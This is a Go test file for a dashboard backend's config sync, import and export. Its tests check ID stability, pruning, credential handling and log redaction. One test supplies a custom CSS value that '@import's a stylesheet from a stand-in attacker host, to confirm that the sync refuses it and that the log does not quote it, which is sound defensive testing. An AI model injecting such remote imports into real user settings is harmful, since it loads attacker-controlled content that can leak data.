package services

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"log"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/nimbus/backend/internal/configfile"
	"github.com/nimbus/backend/internal/dashdoc"
	"github.com/nimbus/backend/internal/models"
	"github.com/nimbus/backend/internal/repository"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// dump is everything the user's dashboard tables hold, timestamps included
func (e *transferEnv) dump(t *testing.T, userID string) string {
	t.Helper()
	out := ""
	for _, table := range []string{"groups", "integrations", "services", "widgets", "user_preferences"} {
		rows, err := e.db.Query(`SELECT * FROM `+table+` WHERE user_id = $1 ORDER BY id`, userID)
		require.NoError(t, err)
		columns, err := rows.Columns()
		require.NoError(t, err)
		for rows.Next() {
			values := make([]any, len(columns))
			targets := make([]any, len(columns))
			for i := range values {
				targets[i] = &values[i]
			}
			require.NoError(t, rows.Scan(targets...))
			out += fmt.Sprintf("%s %v\n", table, values)
		}
		require.NoError(t, rows.Err())
		rows.Close()
	}
	return out
}

func (e *transferEnv) sync(t *testing.T, userID string, doc *dashdoc.Document, prune bool) *dashdoc.Summary {
	t.Helper()
	summary, err := e.svc.Sync(context.Background(), userID, doc, prune)
	require.NoError(t, err)
	return summary
}

// id returns the ID of the user's only row with that name (or title)
func (e *transferEnv) id(t *testing.T, table, column, value string) string {
	t.Helper()
	var id string
	require.NoError(t, e.db.QueryRow(`SELECT id FROM `+table+` WHERE user_id = $1 AND `+column+` = $2`, transferAdmin, value).Scan(&id))
	return id
}

func (e *transferEnv) credentials(t *testing.T, id string) models.IntegrationCredentials {
	t.Helper()
	integration, err := e.svc.Integrations.GetByID(context.Background(), id, transferAdmin)
	require.NoError(t, err)
	blob, err := e.svc.Integrations.GetCredentials(context.Background(), integration)
	require.NoError(t, err)
	creds, err := e.integrations.decryptCredentials(blob, id)
	require.NoError(t, err)
	return creds
}

func changed(c dashdoc.Count) int { return c.Created + c.Updated + c.Removed }

func assertNothingChanged(t *testing.T, summary *dashdoc.Summary) {
	t.Helper()
	assert.Zero(t, changed(summary.Groups)+changed(summary.Integrations)+changed(summary.Services)+changed(summary.Widgets), "%+v", summary)
	assert.False(t, summary.Preferences)
}

func TestSyncOfAnUnchangedDocumentWritesNothing(t *testing.T) {
	env := newTransferEnv(t)
	env.seedDashboard(t)
	doc := env.export(t, transferAdmin)

	// The export of a dashboard describes it: only the group order, which a
	// document has no positions for, is normalised
	first := env.sync(t, transferAdmin, reparse(t, doc), true)
	assert.Zero(t, first.Groups.Created+first.Groups.Removed+changed(first.Integrations)+changed(first.Services)+changed(first.Widgets), "%+v", first)
	assert.Zero(t, first.NeedsCredentials, "stored credentials are kept")
	assert.Zero(t, first.NeedsSecrets, "masked widget secrets keep their stored value")

	before := env.dump(t, transferAdmin)
	files := len(env.images.files)
	second := env.sync(t, transferAdmin, reparse(t, doc), true)
	assertNothingChanged(t, second)
	assert.Equal(t, before, env.dump(t, transferAdmin), "not a single column may change")
	assert.Len(t, env.images.files, files, "no image is stored again")
	assert.Equal(t, "sonarr-secret-key", env.credentials(t, env.id(t, "integrations", "name", "Sonarr")).APIKey)
}

func TestSyncCreatesUpdatesAndRemovesKeepingIDs(t *testing.T) {
	env := newTransferEnv(t)
	env.seedDashboard(t)
	doc := reparse(t, env.export(t, transferAdmin))
	env.sync(t, transferAdmin, doc, true)

	sonarrService := env.id(t, "services", "name", "Sonarr")
	plex := env.id(t, "services", "name", "Plex")
	sonarr := env.id(t, "integrations", "name", "Sonarr")
	notes := env.id(t, "widgets", "title", "Notes")
	media := env.id(t, "groups", "name", "Media")
	otherUsers := env.dump(t, transferUser)

	for i := range doc.Services {
		switch doc.Services[i].Name {
		case "Sonarr":
			doc.Services[i].Description = "TV"
		case "Plex":
			// Only its name still identifies it
			doc.Services[i].URL = "https://plex.example.org"
		}
	}
	// Docs goes, Grafana comes
	doc.Services = append(doc.Services[:2:2], dashdoc.Service{Name: "Grafana", URL: "https://grafana.example.com", Position: 9, GroupRef: "media"})
	require.Equal(t, "Sonarr", doc.Integrations[1].Name)
	doc.Integrations[1].Credentials = &dashdoc.Credentials{APIKey: "rotated-key"}
	doc.Integrations[1].RefreshSeconds = new(120)
	doc.Integrations = append(doc.Integrations, dashdoc.Integration{
		Ref: "radarr", Kind: "radarr", Name: "Radarr", BaseURL: "http://192.168.1.12:7878",
		Credentials: &dashdoc.Credentials{APIKey: "radarr-key"},
	})
	for i := range doc.Widgets {
		if doc.Widgets[i].Title == "Notes" {
			doc.Widgets[i].Config = json.RawMessage(`{"content":"changed"}`)
		}
	}
	doc.Groups[1].Color = "#00ff00"
	doc.Preferences.ThemeMode = new("light")

	summary := env.sync(t, transferAdmin, doc, true)
	assert.Equal(t, dashdoc.Count{Created: 1, Updated: 2, Removed: 1}, summary.Services)
	assert.Equal(t, dashdoc.Count{Created: 1, Updated: 1}, summary.Integrations)
	assert.Equal(t, dashdoc.Count{Updated: 1}, summary.Widgets)
	assert.Equal(t, dashdoc.Count{Updated: 1}, summary.Groups)
	assert.True(t, summary.Preferences)
	assert.Zero(t, summary.NeedsCredentials)

	// Same rows, so status history, snapshots and credentials stay attached
	assert.Equal(t, sonarrService, env.id(t, "services", "name", "Sonarr"))
	assert.Equal(t, plex, env.id(t, "services", "url", "https://plex.example.org"))
	assert.Equal(t, sonarr, env.id(t, "integrations", "name", "Sonarr"))
	assert.Equal(t, notes, env.id(t, "widgets", "title", "Notes"))
	assert.Equal(t, media, env.id(t, "groups", "color", "#00ff00"))
	assert.Equal(t, 3, env.count(t, "services", transferAdmin))

	var status, group string
	require.NoError(t, env.db.QueryRow(`SELECT status FROM services WHERE id = $1`, plex).Scan(&status))
	assert.Equal(t, models.StatusOnline, status, "an update keeps the status")
	require.NoError(t, env.db.QueryRow(`SELECT group_id FROM services WHERE name = 'Grafana'`).Scan(&group))
	assert.Equal(t, media, group)

	assert.Equal(t, "rotated-key", env.credentials(t, sonarr).APIKey)
	assert.Equal(t, "radarr-key", env.credentials(t, env.id(t, "integrations", "name", "Radarr")).APIKey)
	assert.Equal(t, otherUsers, env.dump(t, transferUser))

	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))
}

func TestSyncWithoutPruneOnlyAddsAndUpdates(t *testing.T) {
	env := newTransferEnv(t)
	env.seedDashboard(t)
	doc := &dashdoc.Document{
		Version:     dashdoc.Version,
		Groups:      []dashdoc.Group{{Ref: "media", Name: "Media", Color: "#123456"}, {Ref: "new", Name: "New"}},
		Services:    []dashdoc.Service{{Name: "Plex", URL: "https://plex.example.com", Description: "Films", GroupRef: "new"}},
		Preferences: &dashdoc.Preferences{ThemeMode: new("light")},
	}

	summary := env.sync(t, transferAdmin, doc, false)
	assert.Equal(t, dashdoc.Count{Created: 1, Updated: 1}, summary.Groups)
	assert.Equal(t, dashdoc.Count{Updated: 1}, summary.Services)
	assert.False(t, summary.Preferences, "preferences are only applied by a replace")
	assert.Equal(t, 3, env.count(t, "services", transferAdmin))
	assert.Equal(t, 3, env.count(t, "widgets", transferAdmin))
	assert.Equal(t, 2, env.count(t, "integrations", transferAdmin))

	var position int
	require.NoError(t, env.db.QueryRow(`SELECT position FROM groups WHERE name = 'New'`).Scan(&position))
	assert.Equal(t, 4, position, "behind the groups the user has")
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, false))
}

func TestSyncNeverRemovesTheDefaultGroup(t *testing.T) {
	env := newTransferEnv(t)
	defaultGroup := env.addGroup(t, transferAdmin, "Services", 0, true)
	env.addGroup(t, transferAdmin, "Old", 1, false)

	doc := &dashdoc.Document{Version: dashdoc.Version, Groups: []dashdoc.Group{{Name: "Services"}}}
	summary := env.sync(t, transferAdmin, doc, true)
	assert.Equal(t, dashdoc.Count{Created: 1, Removed: 1}, summary.Groups, "a group is only the default group when the document says so")
	assert.Equal(t, defaultGroup, env.id(t, "groups", "is_default", "1"))
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))

	// A default group in the document is the one the user has
	doc.Groups = []dashdoc.Group{{Name: "Home", Default: true}}
	summary = env.sync(t, transferAdmin, doc, true)
	assert.Equal(t, dashdoc.Count{Updated: 1, Removed: 1}, summary.Groups)
	assert.Equal(t, defaultGroup, env.id(t, "groups", "name", "Home"))
}

func TestSyncIntoAnEmptyAccountStoresCredentials(t *testing.T) {
	env := newTransferEnv(t)
	doc := &dashdoc.Document{
		Version: dashdoc.Version,
		Integrations: []dashdoc.Integration{
			{Ref: "sonarr", Kind: "sonarr", Name: "Sonarr", BaseURL: "http://192.168.1.10:8989", Credentials: &dashdoc.Credentials{APIKey: "from-env"}},
			{Ref: "radarr", Kind: "radarr", Name: "Radarr", BaseURL: "http://192.168.1.12:7878"},
		},
	}
	summary, err := env.svc.Sync(context.Background(), transferFresh, doc, true)
	require.NoError(t, err)
	assert.Equal(t, dashdoc.Count{Created: 2}, summary.Integrations)
	assert.Equal(t, 1, summary.NeedsCredentials, "Radarr has none")

	var id string
	require.NoError(t, env.db.QueryRow(`SELECT id FROM integrations WHERE name = 'Sonarr'`).Scan(&id))
	integration, err := env.svc.Integrations.GetByID(context.Background(), id, transferFresh)
	require.NoError(t, err)
	blob, err := env.svc.Integrations.GetCredentials(context.Background(), integration)
	require.NoError(t, err)
	creds, err := env.integrations.decryptCredentials(blob, id)
	require.NoError(t, err)
	assert.Equal(t, "from-env", creds.APIKey)

	// The wrong field for the auth type is an error, never an empty secret
	doc.Integrations[0].Credentials = &dashdoc.Credentials{Token: "x"}
	_, err = env.svc.Sync(context.Background(), transferFresh, doc, true)
	assert.Equal(t, []string{"integrations[0].credentials"}, issuePaths(t, err))
}

func TestSyncOfAnInvalidDocumentChangesNothing(t *testing.T) {
	env := newTransferEnv(t)
	env.seedDashboard(t)
	before := env.dump(t, transferAdmin)

	doc := reparse(t, env.export(t, transferAdmin))
	doc.Services = append(doc.Services[:1:1], dashdoc.Service{Name: "Broken", URL: "not a url"})
	_, err := env.svc.Sync(context.Background(), transferAdmin, doc, true)
	assert.Equal(t, []string{"services[1]"}, issuePaths(t, err))
	assert.Equal(t, before, env.dump(t, transferAdmin))
}

func TestImportRefusesCredentials(t *testing.T) {
	env := newTransferEnv(t)
	doc := &dashdoc.Document{Version: dashdoc.Version, Integrations: []dashdoc.Integration{{
		Kind: "sonarr", Name: "Sonarr", BaseURL: "http://192.168.1.10:8989", Credentials: &dashdoc.Credentials{APIKey: "k"},
	}}}
	for _, run := range []func(context.Context, string, *dashdoc.Document, dashdoc.Mode) (*dashdoc.Summary, error){env.svc.Apply, env.svc.Preview} {
		_, err := run(context.Background(), transferAdmin, doc, dashdoc.ModeMerge)
		assert.Equal(t, []string{"integrations[0].credentials"}, issuePaths(t, err))
	}
	assert.Zero(t, env.count(t, "integrations", transferAdmin))

	// Sync is not an import mode, also for a document without credentials
	valid := &dashdoc.Document{Version: dashdoc.Version, Services: []dashdoc.Service{{Name: "Plex", URL: "https://plex.example.com"}}}
	_, err := env.svc.Apply(context.Background(), transferAdmin, valid, dashdoc.ModeSync)
	var invalidMode *ValidationError
	require.ErrorAs(t, err, &invalidMode)
	assert.Equal(t, "Mode must be merge or replace", invalidMode.Message)
	assert.Zero(t, env.count(t, "services", transferAdmin))
}

func TestSyncTellsALimitApartFromAMistakeInTheDocument(t *testing.T) {
	env := newTransferEnv(t)
	full := &dashdoc.Document{Version: dashdoc.Version}
	for i := range maxIntegrationsPerUser {
		full.Integrations = append(full.Integrations, dashdoc.Integration{Kind: "sonarr", Name: fmt.Sprintf("Sonarr %d", i), BaseURL: "http://192.168.1.10:8989"})
	}
	env.sync(t, transferFresh, full, false)

	// Without prune the integrations the user has stay, so one more is too many
	more := &dashdoc.Document{Version: dashdoc.Version, Integrations: []dashdoc.Integration{{Kind: "radarr", Name: "Radarr", BaseURL: "http://192.168.1.12:7878"}}}
	_, err := env.svc.Sync(context.Background(), transferFresh, more, false)
	assert.Equal(t, []string{"integrations"}, issuePaths(t, err), "it reads like a mistake in the document")
	assert.ErrorIs(t, err, repository.ErrIntegrationLimitReached, "but the watcher can tell it may pass later")
	assert.Equal(t, maxIntegrationsPerUser, env.count(t, "integrations", transferFresh))

	_, err = env.svc.Sync(context.Background(), transferFresh, &dashdoc.Document{Version: dashdoc.Version, Services: []dashdoc.Service{{Name: "Broken", URL: "not a url"}}}, false)
	assert.NotErrorIs(t, err, repository.ErrIntegrationLimitReached)
	assert.NotErrorIs(t, err, repository.ErrWidgetLimitReached)
}

func TestSyncKeepsWidgetsWithTheSameTypeAndTitleApart(t *testing.T) {
	env := newTransferEnv(t)
	// In the file the widget at position 1 comes first
	doc := &dashdoc.Document{Version: dashdoc.Version, Widgets: []dashdoc.Widget{
		{Type: "markdown", Title: "Notes", Position: 1, Config: json.RawMessage(`{"content":"second"}`)},
		{Type: "markdown", Title: "Notes", Position: 0, Config: json.RawMessage(`{"content":"first"}`)},
	}}
	env.sync(t, transferFresh, doc, true)
	before := env.dump(t, transferFresh)

	assertNothingChanged(t, env.sync(t, transferFresh, doc, true))
	assert.Equal(t, before, env.dump(t, transferFresh), "each widget keeps its row")
}

func TestExportNeverCarriesCredentials(t *testing.T) {
	env := newTransferEnv(t)
	env.seedDashboard(t)
	for _, integration := range env.export(t, transferAdmin).Integrations {
		assert.Nil(t, integration.Credentials)
	}
}

func TestMergeMatchingGroupsUsesTheGroupsTheUserHas(t *testing.T) {
	env := newTransferEnv(t)
	media := env.addGroup(t, transferAdmin, "Media", 0, false)
	env.addGroup(t, transferUser, "Tools", 0, false)
	doc := &dashdoc.Document{
		Version: dashdoc.Version,
		Groups:  []dashdoc.Group{{Ref: "a", Name: "Media"}, {Ref: "b", Name: "Tools"}},
		Services: []dashdoc.Service{
			{Name: "Plex", URL: "https://plex.example.com", GroupRef: "a"},
			{Name: "Gitea", URL: "https://git.example.com", GroupRef: "b"},
		},
	}
	opts := ImportOptions{Mode: dashdoc.ModeMerge, MatchGroups: true, DryRun: true}
	preview, err := env.svc.Import(context.Background(), transferAdmin, doc, opts)
	require.NoError(t, err)
	assert.Equal(t, 1, preview.Groups.Created, "only Tools is new: another user's group is not matched")

	opts.DryRun = false
	summary, err := env.svc.Import(context.Background(), transferAdmin, doc, opts)
	require.NoError(t, err)
	assert.Equal(t, 1, summary.Groups.Created)
	assert.Equal(t, 2, env.count(t, "groups", transferAdmin))

	var group string
	require.NoError(t, env.db.QueryRow(`SELECT group_id FROM services WHERE name = 'Plex'`).Scan(&group))
	assert.Equal(t, media, group)

	// Without the option a merge adds a second group, as before
	_, err = env.svc.Apply(context.Background(), transferAdmin, doc, dashdoc.ModeMerge)
	require.NoError(t, err)
	assert.Equal(t, 4, env.count(t, "groups", transferAdmin))
}

// A config file kept in Git plus the secrets in the environment are all a
// fresh volume needs to get the same dashboard again
func TestConfigFileReproducesTheDashboardOnAFreshVolume(t *testing.T) {
	const file = `
owner: admin@example.com
version: 1
groups:
  - ref: main
    name: Home
    default: true
  - ref: media
    name: Media
    color: "#ff8800"
integrations:
  - ref: sonarr
    kind: sonarr
    name: Sonarr
    base_url: http://192.168.1.10:8989
    credentials:
      api_key: ${SONARR_API_KEY}
services:
  - name: Sonarr
    url: http://192.168.1.10:8989
    icon_type: image_url
    icon_url: https://cdn.jsdelivr.net/gh/homarr-labs/dashboard-icons/svg/sonarr.svg
    position: 0
    group_ref: media
    integration_ref: sonarr
  - name: Router
    url: http://192.168.1.1
    icon: "🌐"
    position: 1
    group_ref: main
    monitoring_enabled: false
widgets:
  - ref: power
    type: custom_api
    title: Power
    position: 2
    config:
      url: http://192.168.1.30/api
      headers:
        - name: Authorization
          value: Bearer ${METER_TOKEN}
      fields:
        - label: Now
          path: power
          unit: W
  - type: calendar
    title: Upcoming
    position: 3
    config:
      integrations: [sonarr]
      days: 7
preferences:
  theme_mode: dark
  layout_mode: classic
  status_strip:
    enabled: true
    chips:
      - source: integration
        ref: sonarr
        kpi: queue
      - source: widget
        ref: power
        kpi: Now
`
	lookup := func(name string) (string, bool) {
		value, ok := map[string]string{"SONARR_API_KEY": "key-from-env", "METER_TOKEN": "token-from-env"}[name]
		return value, ok
	}

	// boot is a server starting on an empty database with the file mounted
	boot := func() (*transferEnv, *dashdoc.Summary) {
		env := newTransferEnv(t)
		parsed, err := configfile.Parse([]byte(file), lookup)
		require.NoError(t, err)
		summary, err := env.svc.Sync(context.Background(), transferFresh, &parsed.Document, true)
		require.NoError(t, err)
		return env, summary
	}

	first, summary := boot()
	assert.Equal(t, dashdoc.Count{Created: 2}, summary.Groups)
	assert.Equal(t, dashdoc.Count{Created: 2}, summary.Services)
	assert.Equal(t, dashdoc.Count{Created: 2}, summary.Widgets)
	assert.Equal(t, dashdoc.Count{Created: 1}, summary.Integrations)
	assert.True(t, summary.Preferences)
	assert.Zero(t, summary.NeedsCredentials, "the credentials came from the environment")
	assert.Zero(t, summary.NeedsSecrets, "and so did the widget's secret")

	// The integration can connect and the widget has its header
	var id, config string
	require.NoError(t, first.db.QueryRow(`SELECT id FROM integrations`).Scan(&id))
	integration, err := first.svc.Integrations.GetByID(context.Background(), id, transferFresh)
	require.NoError(t, err)
	conn, err := first.integrations.Conn(context.Background(), integration)
	require.NoError(t, err)
	assert.Equal(t, "key-from-env", conn.Creds.APIKey)
	require.NoError(t, first.db.QueryRow(`SELECT config FROM widgets WHERE type = 'custom_api'`).Scan(&config))
	assert.Contains(t, config, "Bearer token-from-env")

	// A second fresh volume gives the same dashboard, and a restart on the
	// first changes nothing
	second, _ := boot()
	assert.Equal(t, toJSON(t, first.export(t, transferFresh)), toJSON(t, second.export(t, transferFresh)))

	before := first.dump(t, transferFresh)
	parsed, err := configfile.Parse([]byte(file), lookup)
	require.NoError(t, err)
	restart, err := first.svc.Sync(context.Background(), transferFresh, &parsed.Document, true)
	require.NoError(t, err)
	assertNothingChanged(t, restart)
	assert.Equal(t, before, first.dump(t, transferFresh))

	// The export of it holds neither secret
	exported := toJSON(t, first.export(t, transferFresh))
	assert.NotContains(t, exported, "key-from-env")
	assert.NotContains(t, exported, "token-from-env")
}

// The example in docs/CONFIGURATION.md must stay a file Nimbus applies
func TestDocumentedConfigFileApplies(t *testing.T) {
	docs, err := os.ReadFile("../../../docs/CONFIGURATION.md")
	require.NoError(t, err)
	_, example, found := strings.Cut(string(docs), "```yaml\n# nimbus.yaml\n")
	require.True(t, found, "the example is gone from the docs")
	example, _, _ = strings.Cut(example, "```")

	parsed, err := configfile.Parse([]byte(example), func(name string) (string, bool) { return "value-of-" + name, true })
	require.NoError(t, err)
	assert.Equal(t, "admin@example.com", parsed.Owner)

	env := newTransferEnv(t)
	summary, err := env.svc.Sync(context.Background(), transferFresh, &parsed.Document, true)
	require.NoError(t, err)
	assert.Equal(t, 2, summary.Integrations.Created)
	assert.Equal(t, 2, summary.Services.Created)
	assert.Equal(t, 2, summary.Widgets.Created)
	assert.Zero(t, summary.NeedsCredentials+summary.NeedsSecrets)
}

func TestSyncCarriesTileStyleAndGroupDisplay(t *testing.T) {
	env := newTransferEnv(t)
	doc := &dashdoc.Document{
		Version:     dashdoc.Version,
		Groups:      []dashdoc.Group{{Name: "Quick", TileStyle: models.TileStyleChips}, {Name: "Media"}},
		Preferences: &dashdoc.Preferences{GroupDisplay: new("sections")},
	}
	summary := env.sync(t, transferAdmin, doc, true)
	assert.Equal(t, dashdoc.Count{Created: 2}, summary.Groups)
	assert.True(t, summary.Preferences)
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))

	var style string
	var display *string
	require.NoError(t, env.db.QueryRow(`SELECT tile_style FROM groups WHERE name = 'Quick'`).Scan(&style))
	assert.Equal(t, models.TileStyleChips, style)
	require.NoError(t, env.db.QueryRow(`SELECT group_display FROM user_preferences WHERE user_id = $1`, transferAdmin).Scan(&display))
	require.NotNil(t, display)
	assert.Equal(t, "sections", *display)

	// Changed in the file: updated in place. A group display that is left
	// out follows the layout again.
	quick := env.id(t, "groups", "name", "Quick")
	doc.Groups[0].TileStyle, doc.Groups[1].TileStyle = "", models.TileStyleChips
	doc.Preferences.GroupDisplay = nil
	summary = env.sync(t, transferAdmin, doc, true)
	assert.Equal(t, dashdoc.Count{Updated: 2}, summary.Groups)
	assert.True(t, summary.Preferences)
	assert.Equal(t, quick, env.id(t, "groups", "tile_style", models.TileStyleCards))
	require.NoError(t, env.db.QueryRow(`SELECT group_display FROM user_preferences WHERE user_id = $1`, transferAdmin).Scan(&display))
	assert.Nil(t, display)
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))
}

func TestSyncOnlyPrunesTheListsTheDocumentHas(t *testing.T) {
	env := newTransferEnv(t)
	env.seedDashboard(t)
	before := env.dump(t, transferAdmin)

	// A file that lost its sections (or has a bare `services:`) removes nothing
	assertNothingChanged(t, env.sync(t, transferAdmin, &dashdoc.Document{Version: dashdoc.Version}, true))
	assert.Equal(t, before, env.dump(t, transferAdmin))

	// An explicit empty list is the way to have none; the other kinds stay
	summary := env.sync(t, transferAdmin, &dashdoc.Document{Version: dashdoc.Version, Services: []dashdoc.Service{}}, true)
	assert.Equal(t, 3, summary.Services.Removed)
	assert.Zero(t, changed(summary.Groups)+changed(summary.Integrations)+changed(summary.Widgets), "%+v", summary)
}

type usersByEmail map[string]*models.User

func (u usersByEmail) GetByEmail(email string) (*models.User, error) {
	if user, ok := u[email]; ok {
		return user, nil
	}
	return nil, repository.ErrUserNotFound
}

// Whatever a file holds that the real checks refuse, written out or taken
// from a variable, is not repeated in the log
func TestAConfigFileThatIsRefusedLogsNoneOfItsValues(t *testing.T) {
	const file = `
owner: admin@example.com
version: 1
integrations:
  - kind: sonarr
    name: Sonarr
    base_url: ftp://SENTINEL-user:${SECRET}@sonarr.lan
    credentials:
      api_key: ${SECRET}
services:
  - name: Feed
    url: ftp://files.lan/SENTINEL-literal
    position: 0
  - name: Icon
    url: http://192.168.1.1
    icon_type: image_url
    icon_url: ftp://icons.lan/${SECRET}.png
    position: 1
widgets:
  - type: rss
    position: 2
    config:
      feeds: ["ftp://feeds.lan/?token=${SECRET}"]
  - type: calendar
    position: 3
    config:
      ical_urls: ["ftp://calendar.lan/SENTINEL-private.ics"]
  - type: custom_api
    position: 4
    config:
      url: ftp://meter.lan/${SECRET}
      headers:
        - name: Authorization
          value: Bearer ${SECRET}
      fields:
        - label: Now
          path: power
`
	env := newTransferEnv(t)
	path := filepath.Join(t.TempDir(), "nimbus.yaml")
	require.NoError(t, os.WriteFile(path, []byte(file), 0o600))
	var logged bytes.Buffer
	log.SetOutput(&logged)
	t.Cleanup(func() { log.SetOutput(os.Stderr) })

	watcher := configfile.NewWatcher(configfile.Options{
		Path: path, Prune: true,
		Lookup: func(string) (string, bool) { return "SENTINEL-from-env", true },
	}, env.svc, usersByEmail{"admin@example.com": {ID: transferFresh, Role: "admin"}})
	watcher.Check(context.Background())

	for _, where := range []string{"integrations[0]", "services[0]", "services[1]", "widgets[0]", "widgets[1]", "widgets[2]"} {
		assert.Contains(t, logged.String(), where, "the log tells where the file is wrong")
	}
	assert.NotContains(t, logged.String(), "SENTINEL", "and nothing of what it holds there")
}

// A sync that removes a service keeps its icon file while another service
// uses it, as the import does
func TestSyncKeepsAnIconAnotherServiceUses(t *testing.T) {
	env := newTransferEnv(t)
	env.images.files["shared.png"] = pngImage
	for _, user := range []string{transferAdmin, transferUser} {
		env.addService(t, user, models.Service{Name: "NAS", URL: "http://nas.lan", IconType: models.IconTypeImageUpload, IconImagePath: "shared.png"})
	}

	summary := env.sync(t, transferAdmin, &dashdoc.Document{Version: dashdoc.Version, Services: []dashdoc.Service{}}, true)

	assert.Equal(t, 1, summary.Services.Removed)
	assert.Contains(t, env.images.files, "shared.png")
}

func TestSyncAppliesTheThemeSettings(t *testing.T) {
	env := newTransferEnv(t)
	theme := func() (preset, font, source, css string, mono bool) {
		t.Helper()
		require.NoError(t, env.db.QueryRow(`SELECT theme_preset, theme_font, icon_source, custom_css, kpi_mono FROM user_preferences WHERE user_id = $1`, transferAdmin).
			Scan(&preset, &font, &source, &css, &mono))
		return
	}
	doc := &dashdoc.Document{Version: dashdoc.Version, Preferences: &dashdoc.Preferences{
		ThemePreset: new("nord"), ThemeFont: new("inter"), KpiMono: new(true), IconSource: new("selfhst"),
		CustomCSS: new(".card { border-radius: 0; }"),
	}}
	assert.True(t, env.sync(t, transferAdmin, doc, true).Preferences)
	preset, font, source, css, mono := theme()
	assert.Equal(t, []any{"nord", "inter", "selfhst", ".card { border-radius: 0; }", true}, []any{preset, font, source, css, mono})

	before := env.dump(t, transferAdmin)
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))
	assert.Equal(t, before, env.dump(t, transferAdmin))

	// A change of one of them alone is a change
	doc.Preferences.ThemePreset = new("dracula")
	assert.True(t, env.sync(t, transferAdmin, doc, true).Preferences)
	doc.Preferences.CustomCSS = new(".card { border-radius: 4px; }")
	assert.True(t, env.sync(t, transferAdmin, doc, true).Preferences)
	preset, _, _, css, _ = theme()
	assert.Equal(t, []any{"dracula", ".card { border-radius: 4px; }"}, []any{preset, css})

	// Left out, a setting keeps the value the user has; "" clears the CSS
	doc.Preferences = &dashdoc.Preferences{ThemeFont: new("system")}
	assert.True(t, env.sync(t, transferAdmin, doc, true).Preferences)
	preset, font, source, css, mono = theme()
	assert.Equal(t, []any{"dracula", "system", "selfhst", ".card { border-radius: 4px; }", true}, []any{preset, font, source, css, mono})
	doc.Preferences.CustomCSS = new("")
	assert.True(t, env.sync(t, transferAdmin, doc, true).Preferences)
	_, _, _, css, _ = theme()
	assert.Empty(t, css)
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))
}

func TestSyncAppliesTheLanguage(t *testing.T) {
	env := newTransferEnv(t)
	language := func() *string {
		t.Helper()
		var code *string
		require.NoError(t, env.db.QueryRow(`SELECT language FROM user_preferences WHERE user_id = $1`, transferAdmin).Scan(&code))
		return code
	}
	doc := &dashdoc.Document{Version: dashdoc.Version, Preferences: &dashdoc.Preferences{ThemeMode: new("dark"), Language: new("")}}

	// "" is what an export says for the browser's language: no change of
	// its own
	assert.True(t, env.sync(t, transferAdmin, doc, true).Preferences)
	assert.Nil(t, language())
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))

	// A change of the language alone is a change
	doc.Preferences.Language = new("nl")
	assert.True(t, env.sync(t, transferAdmin, doc, true).Preferences)
	assert.Equal(t, new("nl"), language())
	before := env.dump(t, transferAdmin)
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))
	assert.Equal(t, before, env.dump(t, transferAdmin))

	// Left out, it keeps the user's; "" goes back to the browser's
	doc.Preferences.Language = nil
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))
	assert.Equal(t, new("nl"), language())
	doc.Preferences.Language = new("")
	assert.True(t, env.sync(t, transferAdmin, doc, true).Preferences)
	assert.Nil(t, language())
	assertNothingChanged(t, env.sync(t, transferAdmin, doc, true))
}

func TestSyncRefusesCustomCSSWithoutQuotingIt(t *testing.T) {
	env := newTransferEnv(t)
	const file = "owner: admin@example.com\nversion: 1\npreferences:\n  theme_preset: nord\n  custom_css: \"@import url(https://evil.example/steal.css); .card { color: red; }\"\n"
	parsed, err := configfile.Parse([]byte(file), func(string) (string, bool) { return "", false })
	require.NoError(t, err)

	_, err = env.svc.Sync(context.Background(), transferAdmin, &parsed.Document, true)
	assert.Equal(t, []string{"preferences.custom_css"}, issuePaths(t, err))
	assert.Zero(t, env.count(t, "user_preferences", transferAdmin), "nothing of the file is applied")

	// What the watcher logs names the field, never the CSS
	reason := parsed.Reason(err)
	assert.Contains(t, reason, "preferences.custom_css")
	assert.NotContains(t, reason, "evil.example")
	assert.NotContains(t, reason, "color: red")
}
